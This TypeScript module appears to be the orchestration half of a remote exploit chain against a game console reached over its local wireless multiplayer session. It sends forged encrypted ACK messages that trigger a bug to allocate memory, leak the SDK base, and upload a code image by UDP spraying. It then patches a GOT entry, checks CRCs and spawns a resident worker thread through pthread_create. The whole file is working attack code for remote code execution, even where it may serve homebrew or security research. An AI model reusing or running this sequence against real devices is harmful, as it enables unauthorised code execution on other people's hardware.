/**
 * Bug 2 + the 11-ACK bootstrap, driven over a live seat: the orchestration half.
 * Every per-stage ACK builder and reply parser is pure and byte-diffed, in
 * `@sv-chain/entry`'s `bootstrap-sequence.ts`; this module only sequences them —
 * fire the stages in `SERVE_HOLD_STAGE_ORDER`, wait where a stage expects a
 * reply, retry only `SERVE_HOLD_RETRYABLE_STAGES`, spray the three upload chunks
 * while their bind/Recv window is live, and NEVER retransmit `pthread_create`
 * (a lost reply there still spawned a worker; a second spawn would collide on
 * `loopPort` and overwrite `fdSlot`). After the spawn it waits for the worker's
 * `LPUP` marker, runs a >=2-exchange live self-test, and only then returns the
 * handoff `@sv-chain/cli`'s `runLive` needs.
 *
 * Two transports are in play, split exactly as the live Python run and
 * `@sv-chain/engine`'s `udp.ts` note describe:
 *   - the forged reliable-ACKs go into the Pia session, encrypted, over the same
 *     radio path the (live-proven) leak uses — `AckSender`;
 *   - the upload sprays, the self-test datagrams, the ACK replies and the
 *     worker's LPUP are plain UDP on the LDN link — `LoopIo`. The same socket
 *     then drives the engine ladder, so nothing is rebound between bootstrap and
 *     the ladder.
 *
 * Both are injected so the whole sequence runs offline against a hostile mock
 * console that starts in the worst case; `bootstrapWorker`
 * builds the real ones from a seated `GuestSession`.
 */

import {
  buildCheckGotStep,
  buildCheckImageCrcStep,
  buildCrcSdkStep,
  buildFixGotStep,
  buildForgedAckMessage,
  buildMallocStep,
  buildPthreadCreateStep,
  buildQuerySdkStep,
  buildSdkpeekStep,
  buildUploadImageSteps,
  buildZeroResumeStep,
  checkQuerySdkRecord,
  LOOP_SERVE_LPUP,
  parseCheckGotReply,
  parseCrc32Reply,
  parseMallocReply,
  parsePthreadCreateReply,
  parseQueryMemoryRecord,
  parseSdkpeekReply,
  type AckBuilderKwargs,
} from '../entry/index.ts';
import { ARENA_SIZE, buildSelftestDatagram, GREETING_SDK_CRC32 } from '../serve/index.ts';
import { BoundaryError, CleanError, NodeUdpTransport, type UdpTransport } from '../engine/index.ts';
import { trace } from '../log.ts';
import type { GuestSession } from './guestSession.ts';

/** Encrypts and sends one whole forged reliable-ACK message to the console. */
export interface AckSender {
  send(message: Uint8Array): Promise<void>;
}

/** The plain-UDP leg: datagrams to `consoleIp:loopPort`, and every console->PC
 * reply. `srcPort` separates a worker datagram (from `loopPort`) from an ACK
 * reply (from an ephemeral console port). */
export interface LoopIo {
  send(data: Uint8Array): Promise<void>;
  recv(timeoutMs: number): Promise<{ data: Uint8Array; srcPort: number } | null>;
}

export interface BootstrapTiming {
  /** Pause between ACKs: a deliberate protocol gap, so the console finishes one before the next. */
  gapMs?: number;
  /** How long to wait for a stage's UDP reply before retrying (retryable) or failing. */
  replyTimeoutMs?: number;
  /** How long to wait for the worker's LPUP after `pthread_create`'s reply. */
  workerTimeoutMs?: number;
  /** How many times a retryable stage is re-fired on a reply timeout. */
  retries?: number;
  /** Combined self-test exchanges before the handoff. Must be >= 2 (one cannot catch layout bugs). */
  selftestCount?: number;
  /** How long to keep spraying each upload chunk at `loopPort`. */
  uploadSprayMs?: number;
  /** Interval between chunk sprays. */
  uploadSprayIntervalMs?: number;
  /** First self-test `arg0`; each exchange uses `base + i` and expects it back. */
  selftestArg0Base?: number;
}

const DEFAULT_TIMING: Required<BootstrapTiming> = {
  gapMs: 500,
  replyTimeoutMs: 3000,
  workerTimeoutMs: 5000,
  retries: 3,
  selftestCount: 2,
  uploadSprayMs: 450,
  uploadSprayIntervalMs: 20,
  selftestArg0Base: 0x5e1f0000,
};

export type BootstrapStep =
  | 'malloc' | 'sdkpeek' | 'upload' | 'check_got' | 'fix_got' | 'query_sdk'
  | 'crc_sdk' | 'check_image_crc' | 'zero_resume' | 'pthread_create'
  | 'lpup' | 'selftest';

export type BootstrapProgress =
  | { readonly step: 'malloc'; readonly pointer: bigint }
  | { readonly step: 'sdkpeek'; readonly sdkBase: bigint }
  | { readonly step: 'upload'; readonly chunk: number; readonly of: number }
  | { readonly step: 'check_got'; readonly ok: boolean; readonly fixing: boolean }
  | { readonly step: 'query_sdk' }
  | { readonly step: 'crc_sdk' }
  | { readonly step: 'check_image_crc' }
  | { readonly step: 'zero_resume' }
  | { readonly step: 'pthread_create' }
  | { readonly step: 'lpup' }
  | { readonly step: 'selftest'; readonly index: number; readonly of: number }
  | { readonly step: 'retransmit'; readonly stage: BootstrapStep; readonly attempt: number; readonly of: number }
  | { readonly step: 'wrong_port_lpup'; readonly srcPort: number };

/** Everything `@sv-chain/cli`'s `runLive` needs to drive the ladder, plus the
 * provenance of each address. Same shape as `serve_hold.json`. */
export interface WorkerHandoff {
  readonly mainBase: bigint;
  readonly sdkBase: bigint;
  readonly pointer: bigint;
  readonly loopPort: number;
  readonly replyPort: number;
  readonly consoleIp: string;
  readonly pcIp: string;
  readonly imageCrc: number;
}

export interface RunBootstrapDeps {
  readonly ackSender: AckSender;
  readonly loop: LoopIo;
  readonly mainBase: bigint;
  readonly pcIp: string;
  readonly consoleIp: string;
  readonly loopPort: number;
  readonly replyPort: number;
  readonly timing?: BootstrapTiming;
  readonly onProgress?: (event: BootstrapProgress) => void;
  readonly signal?: AbortSignal;
}

function sleep(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function bytesEqual(a: Uint8Array, b: Uint8Array): boolean {
  if (a.length !== b.length) return false;
  for (let i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
  return true;
}

function hex(data: Uint8Array): string {
  return Array.from(data, (b) => b.toString(16).padStart(2, '0')).join('');
}

function u64le(value: number | bigint): Uint8Array {
  const out = new Uint8Array(8);
  new DataView(out.buffer).setBigUint64(0, BigInt(value) & ((1n << 64n) - 1n), true);
  return out;
}

/**
 * Runs the whole sequence against the two injected transports and returns the
 * handoff, or throws a classified error (`CleanError` if the console is still
 * healthy and the seat can be retaken; `BoundaryError` if a worker may have
 * spawned or the console otherwise needs a reboot before anything touches it
 * again; a lost `pthread_create` reply is exactly that boundary).
 */
export async function runBootstrap(deps: RunBootstrapDeps): Promise<WorkerHandoff> {
  const t = { ...DEFAULT_TIMING, ...deps.timing };
  if (t.selftestCount < 2) throw new RangeError(`selftestCount must be >= 2 (one exchange cannot catch layout bugs), got ${t.selftestCount}`);
  const { ackSender, loop, mainBase, pcIp, consoleIp, loopPort, replyPort } = deps;
  const report = (event: BootstrapProgress): void => {
    trace({ rec: 'bootstrap', ...event, ...('pointer' in event ? { pointer: `0x${event.pointer.toString(16)}` } : {}), ...('sdkBase' in event ? { sdkBase: `0x${event.sdkBase.toString(16)}` } : {}) });
    deps.onProgress?.(event);
  };
  const checkAbort = (): void => {
    if (deps.signal?.aborted) throw new CleanError('bootstrap aborted by caller');
  };

  const fire = (kwargs: AckBuilderKwargs): Promise<void> => ackSender.send(buildForgedAckMessage(kwargs));

  // Worker datagrams (from loopPort) seen while waiting for a stage reply are
  // BUFFERED, not dropped: the worker's LPUP can race ahead of pthread_create's
  // own reply (the reply comes from the ACK's ephemeral socket, the LPUP from
  // the freshly spawned worker), and a dropped LPUP would fail the LPUP wait for
  // a worker that is actually up. The Python ServeHoldFlow routes both every
  // tick for the same reason.
  const workerQueue: Uint8Array[] = [];

  // A bootstrap-stage reply: the next datagram from a non-loopPort source.
  async function recvAckReply(timeoutMs: number): Promise<Uint8Array | null> {
    const until = Date.now() + timeoutMs;
    for (;;) {
      const left = until - Date.now();
      if (left <= 0) return null;
      const dg = await loop.recv(left);
      if (!dg) return null;
      if (dg.srcPort === loopPort) {
        workerQueue.push(dg.data);
        continue;
      }
      return dg.data;
    }
  }

  async function stageReply(stage: BootstrapStep, kwargs: AckBuilderKwargs, retryable: boolean): Promise<Uint8Array> {
    const attempts = retryable ? t.retries + 1 : 1;
    for (let attempt = 1; attempt <= attempts; attempt++) {
      checkAbort();
      await fire(kwargs);
      const reply = await recvAckReply(t.replyTimeoutMs);
      if (reply) return reply;
      if (attempt < attempts) {
        report({ step: 'retransmit', stage, attempt, of: attempts - 1 });
        continue;
      }
    }
    if (retryable) {
      throw new CleanError(`no reply to ${stage} after ${attempts} attempt(s) within ${t.replyTimeoutMs}ms each; the console is fine, reseat and retry`);
    }
    throw new BoundaryError(`no reply to ${stage} within ${t.replyTimeoutMs}ms; NOT retransmitting (a lost-reply retry could spawn a second worker and collide on loop port ${loopPort}); reboot and reseat`);
  }

  // --- 1. malloc -------------------------------------------------------------
  const mallocReply = await stageReply('malloc', buildMallocStep(mainBase, pcIp, replyPort, ARENA_SIZE), true);
  const pointer = parseMallocReply(mallocReply);
  report({ step: 'malloc', pointer });
  await sleep(t.gapMs);

  // --- 2. sdkpeek ------------------------------------------------------------
  const sdkReply = await stageReply('sdkpeek', buildSdkpeekStep(mainBase, pcIp, replyPort), true);
  const sdkBase = parseSdkpeekReply(sdkReply);
  report({ step: 'sdkpeek', sdkBase });
  await sleep(t.gapMs);

  // --- 3. upload_image (3 Recv-uploader ACKs + spray; no replies) ------------
  const { image, steps } = buildUploadImageSteps(mainBase, sdkBase, pointer, pcIp, loopPort, replyPort);
  for (const step of steps) {
    checkAbort();
    await fire(step.kwargs);
    // Spray the chunk at loopPort while the ACK's bind/sleep/Recv window is live.
    const until = Date.now() + t.uploadSprayMs;
    while (Date.now() < until) {
      await loop.send(step.chunk);
      await sleep(t.uploadSprayIntervalMs);
    }
    report({ step: 'upload', chunk: step.chunkIndex + 1, of: step.chunkCount });
    await sleep(t.gapMs);
  }

  // --- 4. check_got (+ conditional fix_got) ----------------------------------
  let got = parseCheckGotReply(await stageReply('check_got', buildCheckGotStep(mainBase, pcIp, replyPort), true), sdkBase);
  report({ step: 'check_got', ok: got.ok, fixing: !got.ok });
  if (!got.ok) {
    for (const kw of buildFixGotStep(mainBase, sdkBase)) await fire(kw); // fire-and-forget
    await sleep(t.gapMs);
    got = parseCheckGotReply(await stageReply('check_got', buildCheckGotStep(mainBase, pcIp, replyPort), true), sdkBase);
    report({ step: 'check_got', ok: got.ok, fixing: false });
    if (!got.ok) {
      throw new CleanError(`GOT slot still 0x${got.value.toString(16)} != 0x${got.expected.toString(16)} after the lazy-bind poke; reseat and retry`);
    }
  }
  await sleep(t.gapMs);

  // --- 5. query_sdk ----------------------------------------------------------
  const record = parseQueryMemoryRecord(await stageReply('query_sdk', buildQuerySdkStep(mainBase, pointer, sdkBase, pcIp, replyPort), true));
  if (!checkQuerySdkRecord(record, sdkBase)) {
    throw new CleanError(
      `QueryMemory(sdk) differs from the qualify check: got address=0x${record.address.toString(16)} size=0x${record.size.toString(16)} type=${record.type} perm=${record.permissions} attr=${record.attributes}`,
    );
  }
  report({ step: 'query_sdk' });
  await sleep(t.gapMs);

  // --- 6. crc_sdk ------------------------------------------------------------
  const sdkCrc = parseCrc32Reply(await stageReply('crc_sdk', buildCrcSdkStep(mainBase, sdkBase, pcIp, replyPort), true));
  if (sdkCrc !== BigInt(GREETING_SDK_CRC32)) {
    throw new CleanError(`crc32(0, sdk, sdk text size) = 0x${sdkCrc.toString(16)} != expected ${GREETING_SDK_CRC32}; reseat and retry`);
  }
  report({ step: 'crc_sdk' });
  await sleep(t.gapMs);

  // --- 7. check_image_crc (abort the spawn on mismatch) ---------------------
  const imgCrc = parseCrc32Reply(await stageReply('check_image_crc', buildCheckImageCrcStep(mainBase, sdkBase, pointer, pcIp, replyPort), true));
  if (imgCrc !== BigInt(image.imageCrc)) {
    throw new CleanError(`resident image CRC mismatch: console 0x${imgCrc.toString(16)} != PC 0x${image.imageCrc.toString(16)}; aborting the spawn, reseat and retry`);
  }
  report({ step: 'check_image_crc' });
  await sleep(t.gapMs);

  // --- 8. zero_resume (one self-contained poke ACK; fire-and-forget) ---------
  for (const kw of buildZeroResumeStep(mainBase, pointer)) await fire(kw);
  report({ step: 'zero_resume' });
  await sleep(t.gapMs);

  // --- 9. pthread_create (NEVER retransmitted) -------------------------------
  const spawn = parsePthreadCreateReply(await stageReply('pthread_create', buildPthreadCreateStep(mainBase, sdkBase, pointer, pcIp, replyPort), false));
  if (!spawn.ok) {
    throw new BoundaryError(`pthread_create returned ${spawn.result} (negated errno); the spawn failed; reboot and reseat`);
  }
  report({ step: 'pthread_create' });

  // --- 10. LPUP (the worker's one startup marker, from loopPort) -------------
  await waitForLpup();

  // --- 11. >=2-exchange live self-test ---------------------------------------
  for (let i = 0; i < t.selftestCount; i++) {
    checkAbort();
    const arg0 = t.selftestArg0Base + i;
    await loop.send(buildSelftestDatagram(Number(pointer), Number(mainBase), Number(sdkBase), arg0));
    const expected = u64le(arg0);
    const reply = await recvFromLoop(t.replyTimeoutMs);
    if (!reply) {
      throw new BoundaryError(`self-test #${i + 1}/${t.selftestCount} reply absent within ${t.replyTimeoutMs}ms from loop port ${loopPort}; worker stalled; reboot and reseat`);
    }
    if (!bytesEqual(reply, expected)) {
      throw new BoundaryError(`self-test #${i + 1}/${t.selftestCount} bad reply from loop port ${loopPort}: got ${hex(reply)}, expected ${hex(expected)} (a0=0x${arg0.toString(16)}); reboot and reseat`);
    }
    report({ step: 'selftest', index: i + 1, of: t.selftestCount });
    if (i + 1 < t.selftestCount) await sleep(t.gapMs);
  }

  return { mainBase, sdkBase, pointer, loopPort, replyPort, consoleIp, pcIp, imageCrc: image.imageCrc };

  // --- post-spawn receive helpers (worker datagrams, from loopPort) ----------
  async function waitForLpup(): Promise<void> {
    // Any loopPort datagram buffered during the pthread_create reply wait was a
    // correct-port worker datagram (recvAckReply only buffers srcPort===loopPort).
    while (workerQueue.length) {
      const buffered = workerQueue.shift()!;
      if (bytesEqual(buffered, LOOP_SERVE_LPUP)) {
        report({ step: 'lpup' });
        return;
      }
    }
    const until = Date.now() + t.workerTimeoutMs;
    let wrongPort: number | null = null;
    for (;;) {
      const left = until - Date.now();
      if (left <= 0) {
        const extra = wrongPort === null ? '' : ` (an LPUP did arrive from port ${wrongPort}: the worker's Bind(0.0.0.0:${loopPort}) likely hit EADDRINUSE behind a resident worker from an earlier run)`;
        throw new BoundaryError(`no LPUP from loop port ${loopPort} within ${t.workerTimeoutMs}ms of pthread_create's reply; worker SETUP/Bind did not complete${extra}; reboot and reseat`);
      }
      const dg = await loop.recv(left);
      if (!dg) continue;
      if (!bytesEqual(dg.data, LOOP_SERVE_LPUP)) continue;
      if (dg.srcPort !== loopPort) {
        if (wrongPort === null) {
          wrongPort = dg.srcPort;
          report({ step: 'wrong_port_lpup', srcPort: dg.srcPort });
        }
        continue;
      }
      report({ step: 'lpup' });
      return;
    }
  }

  async function recvFromLoop(timeoutMs: number): Promise<Uint8Array | null> {
    if (workerQueue.length) return workerQueue.shift()!; // a worker datagram buffered earlier
    const until = Date.now() + timeoutMs;
    for (;;) {
      const left = until - Date.now();
      if (left <= 0) return null;
      const dg = await loop.recv(left);
      if (!dg) return null;
      if (dg.srcPort !== loopPort) continue; // an ACK reply straggling in; the self-test only trusts loopPort
      return dg.data;
    }
  }
}

/** A fresh high port each run: workers outlive the PC run, and a reboot clears
 * old ones, but within one game process a reused port collides. [32000, 48000). */
export function chooseLoopPort(): number {
  const lo = 32000;
  const hi = 48000;
  const buf = new Uint32Array(1);
  crypto.getRandomValues(buf);
  return lo + (buf[0]! % (hi - lo));
}

/** The addresses a transport must straddle: bound to our side, aimed at the console's loop port. */
export interface TransportParams {
  readonly localAddress: string;
  readonly localPort: number;
  readonly remoteAddress: string;
  readonly remotePort: number;
}

/** Builds the plain-UDP leg once the ports are chosen. The default binds a kernel socket; the ESP32
 * path supplies one that rides the board instead (there is no host interface to bind). */
export type OpenTransport = (params: TransportParams) => Promise<UdpTransport>;

/** The Linux path, unchanged: a `node:dgram` socket bound to our address, aimed at the console. */
const openKernelTransport: OpenTransport = (params) => NodeUdpTransport.bind(params);

export interface BootstrapWorkerOptions {
  readonly mainBase: bigint;
  readonly pcIp: string;
  readonly consoleIp: string;
  readonly loopPort?: number;
  readonly replyPort?: number;
  readonly timing?: BootstrapTiming;
  readonly onProgress?: (event: BootstrapProgress) => void;
  readonly signal?: AbortSignal;
  /** How the plain-UDP leg is built. Omitted, a kernel socket — the live-proven Linux path. */
  readonly openTransport?: OpenTransport;
}

export interface BootstrapWorkerResult {
  readonly handoff: WorkerHandoff;
  /** The live UDP transport, already bound to `pcIp:replyPort` and aimed at
   * `consoleIp:loopPort`. Hand it straight to the engine ladder so nothing is
   * rebound between bootstrap and the serve loop. The caller closes it. */
  readonly transport: UdpTransport;
}

/**
 * Builds the real `AckSender` (the seat's encrypted radio send) and `LoopIo`
 * (a plain-UDP socket bound to `pcIp:replyPort`, aimed at `consoleIp:loopPort`)
 * and runs the bootstrap. On any failure the socket is closed; on success it is
 * returned for the ladder to reuse.
 */
export async function bootstrapWorker(session: GuestSession, options: BootstrapWorkerOptions): Promise<BootstrapWorkerResult> {
  const loopPort = options.loopPort ?? chooseLoopPort();
  const replyPort = options.replyPort ?? 31337;
  const open = options.openTransport ?? openKernelTransport;
  const transport = await open({
    localAddress: options.pcIp,
    localPort: replyPort,
    remoteAddress: options.consoleIp,
    remotePort: loopPort,
  });
  const ackSender: AckSender = { send: (message) => session.sendRawMessage(message) };
  const loop: LoopIo = {
    send: (data) => transport.send(data),
    recv: async (ms) => {
      const dg = await transport.recv(ms);
      return dg ? { data: dg.data, srcPort: dg.port } : null;
    },
  };
  try {
    const handoff = await runBootstrap({
      ackSender,
      loop,
      mainBase: options.mainBase,
      pcIp: options.pcIp,
      consoleIp: options.consoleIp,
      loopPort,
      replyPort,
      ...(options.timing ? { timing: options.timing } : {}),
      ...(options.onProgress ? { onProgress: options.onProgress } : {}),
      ...(options.signal ? { signal: options.signal } : {}),
    });
    return { handoff, transport };
  } catch (err) {
    await transport.close().catch(() => {});
    throw err;
  }
}
